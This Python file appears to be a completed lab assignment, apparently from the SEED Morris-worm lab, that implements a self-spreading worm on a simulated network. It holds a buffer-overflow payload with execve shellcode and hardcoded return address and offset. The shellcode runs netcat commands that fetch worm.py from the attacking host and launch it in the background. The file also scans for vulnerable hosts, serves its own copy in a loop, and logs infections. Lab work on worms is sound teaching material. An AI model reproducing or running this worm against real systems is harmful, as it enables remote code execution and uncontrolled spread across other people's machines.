#!/bin/env python3
import sys
import os
import time
import socket
import subprocess
from random import randint, shuffle

VULN_PORT      = 9090          # SEED vulnerable server (runs on every host = a real target)
WORM_PORT      = 7070          # worm's own serve loop (open == host already infected)

# Task 4: nano-Internet address space
AS_RANGE   = range(151, 156)
HOST_RANGE = range(70, 81)

PREVENT_REINFECTION = True    # never re-attack an already-infected host
REINFECT_1_IN  = 7            # deliberate Morris re-infection rate (~1 in 7)

ATTACK_INTERVAL = 2 

# Task 3
# This host's own IP - the victim pulls worm.py from here
_ips = subprocess.check_output("hostname -I", shell=True).decode().split()
myIP = [ip for ip in _ips if ip.startswith("10.")][0]

cmd1 = f"nc -w5 {myIP} {WORM_PORT} > worm.py;".ljust(60)   # download worm.py from our predecessor (myIP) over WORM_PORT
cmd2 = "nohup python3 worm.py > /dev/null 2>&1 &".ljust(60)   # launch it so the worm keeps crawling from the victim
cmd3 = "*".rjust(60)                       # 59 spaces + '*'
assert len(cmd1) == 60 and len(cmd2) == 60 and len(cmd3) == 60

# You can use this shellcode to run any command you want
shellcode= (
   "\xeb\x2c\x59\x31\xc0\x88\x41\x19\x88\x41\x1c\x31\xd2\xb2\xd0\x88"
   "\x04\x11\x8d\x59\x10\x89\x19\x8d\x41\x1a\x89\x41\x04\x8d\x41\x1d"
   "\x89\x41\x08\x31\xc0\x89\x41\x0c\x31\xd2\xb0\x0b\xcd\x80\xe8\xcf"
   "\xff\xff\xff"
   "AAAABBBBCCCCDDDD" 
   "/bin/bash*"
   "-c*"
   + cmd1 + cmd2 + cmd3
).encode('latin-1')


# Create the badfile (the malicious payload)
def createBadfile():
   content = bytearray(0x90 for i in range(500))
   # Put the shellcode at the end
   content[500 - len(shellcode):] = shellcode

   # Derived from the server's printed ebp/buffer
   # If the attack fails on your machine, re-derive: offset = ebp - buffer + 4, ret = ebp + ~100
   ret    = 0xffffd65c
   offset = 116
   content[offset:offset + 4] = (ret).to_bytes(4,byteorder='little')

   # Save the binary code to file
   with open('badfile', 'wb') as f:
      f.write(content)


# Is a TCP port open on ip? Used both to find live targets (9090)
# and to detect an already-infected host (7070).
def is_port_open(ip, port, timeout=2):
   try:
      with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
         s.settimeout(timeout)
         return s.connect_ex((ip, port)) == 0
   except OSError:
      return False


# Task 7: an infected host is already running the serve loop on WORM_PORT,
# so that port answering is the worm's "already here" marker.
def already_infected(ip):
   return is_port_open(ip, WORM_PORT)


# Find the next victim (return an IP address, or None if none found).
# Scans the nano Internet for a host with the vulnerable server up,
# skipping ourselves and (usually) hosts already infected.
def getNextTarget():
   candidates = [f"10.{x}.0.{y}" for x in AS_RANGE for y in HOST_RANGE]
   shuffle(candidates)
   for ip in candidates:
      if ip == myIP:
         continue
      # Must have the vulnerable server listening to be a real target.
      if not is_port_open(ip, VULN_PORT):
         continue
      if already_infected(ip):
         # Task 5: normally skip. With PREVENT_REINFECTION off, re-infect
         # ~1-in-REINFECT_1_IN anyway -- the Morris bug (defense demo).
         if PREVENT_REINFECTION or randint(1, REINFECT_1_IN) != 1:
            continue
      return ip
   return None


############################################################### 
# Task 5: If a worm is already serving on this host,
# don't start a second one (closes the re-infection race). Disabled when we
# are deliberately demonstrating the Morris bug.
if PREVENT_REINFECTION and is_port_open("127.0.0.1", WORM_PORT, timeout=1):
   print("Worm already running on this host; exiting.", flush=True)
   sys.exit(0)

print("The worm has arrived on this host ^_^", flush=True)

# This is for visualization. It sends an ICMP echo message to 
# a non-existing machine every 2 seconds so the Map
# flashes this node (set the filter "icmp and dst 1.2.3.4").
subprocess.Popen(["ping -q -i2 1.2.3.4"], shell=True)

# Create the badfile 
createBadfile()

# Task 3: self-duplication
# Serve this worm's own copy to the next victim 
subprocess.Popen(["while true; do nc -lnv 7070 -q1 < worm.py; done"], shell=True)

# Task 8: log every infection
# Format: epoch_ts,source_ip,target_ip
def log_infection(targetIP):
    with open("infections.log", "a") as f:
        f.write(f"{time.time():.3f},{myIP},{targetIP}\n")


# Launch the attack on other servers -- spread until the subnet is saturated.
while True:
    targetIP = getNextTarget()
    # No reachable, not-already-infected target right now -- wait and rescan.
    if targetIP is None:
        time.sleep(10)
        continue

    # Send the malicious payload to the target host
    print(f"**********************************", flush=True)
    print(f">>>>> Attacking {targetIP} <<<<<", flush=True)
    print(f"**********************************", flush=True)
    subprocess.run([f"cat badfile | nc -w3 {targetIP} 9090"], shell=True)
    log_infection(targetIP)

    # Give the shellcode some time to run on the target host
    time.sleep(ATTACK_INTERVAL)

    # Sleep for 10 seconds before attacking another host
    time.sleep(10)
